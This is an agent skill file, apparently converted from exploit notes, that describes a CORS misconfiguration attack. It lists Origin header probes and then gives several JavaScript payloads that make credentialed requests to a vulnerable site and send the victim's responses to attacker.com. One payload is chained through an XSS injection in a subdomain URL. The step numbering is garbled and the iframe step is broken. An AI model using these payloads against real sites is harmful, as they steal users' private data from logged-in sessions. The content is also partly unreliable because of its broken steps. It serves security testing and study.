---
id: challenge-cors-attack-20e7a9
name: cors attack
description: Assume that https://example.com restricts the access by CORS. We try to set domains that are allowed to Origin header.
category: pwn
triggers: [cors attack, general, unknown, cors, attack]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-a5245ea81372
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# cors attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a5245ea81372.json` (`TECH-3E7B6A94CA03EB3E`)
**Source validation:** `imported`

## When to use

- cors attack
- general
- Unknown

## Steps

### 1. Bypass Restriction

Assume that https://example.com restricts the access by CORS. We try to set domains that are allowed to Origin header.

```bash
Origin: https://example.com
Origin: http://localhost
Origin: https://api.example.com
```

### 2. 2. Check if the Response Allowing Cross-Origin

It's reflected the previous reqeust in the response header, you can exploit it.

```bash
Access-Control-Allow-Origin: https://attacker.com
```

### 3. 2. Check if the Response Allowing Cross-Origin (command 2)

It's reflected the previous reqeust in the response header, you can exploit it.

```bash
Access-Control-Allow-Origin: https://vulnerable.com.attacker.com
Access-Control-Allow-Credentials: true
```

### 4. 3. Exploit with Your Malicious Web Page

For example, it's hosted as "https://attacker.com/exploit" or "https://vulnerable.com.attacker.com/exploit". Add the JavaScript code in the web page. It shows the users' sensitive information of the target website in your server's log. Documented artifact: var req = new XMLHttpRequest(); req.onload = reqListener; req.open('GET', 'https://vulnerable.com/details', true); req.withCredentials = true; req.send(); function reqListener() { location = '/log?key=' + this.responseText; }

**Expected:** shows the users' sensitive information of the target website in your server's log.

### 5. 3. Add the iframe to Your Malicious Web Page

For example, it's hosted as "https://attacker.com/exploit". Documented artifact: var req = new XMLHttpRequest(); req.onload = reqListener; req.open('GET', 'https://vulnerable.com/details', true); req.withCredentials = true; req.send(); function reqListener() { location = 'https://attacker.com/log?key=' + encodeURIComponent(this.responseText); } " >

### 6. 3. Add the JavaScript Code to Your Malicious Web Page

It's hosted as "https://attacker.com/exploit" Documented artifact: document.location="http://subdomain.vulnerable.com/?productId=4var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://vulnerable.com/details',true); req.withCredentials = true;req.send();function reqListener() {location='https://attacker.com/log?key='%2bthis.responseText; };%3c/script>&storeId=1"

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
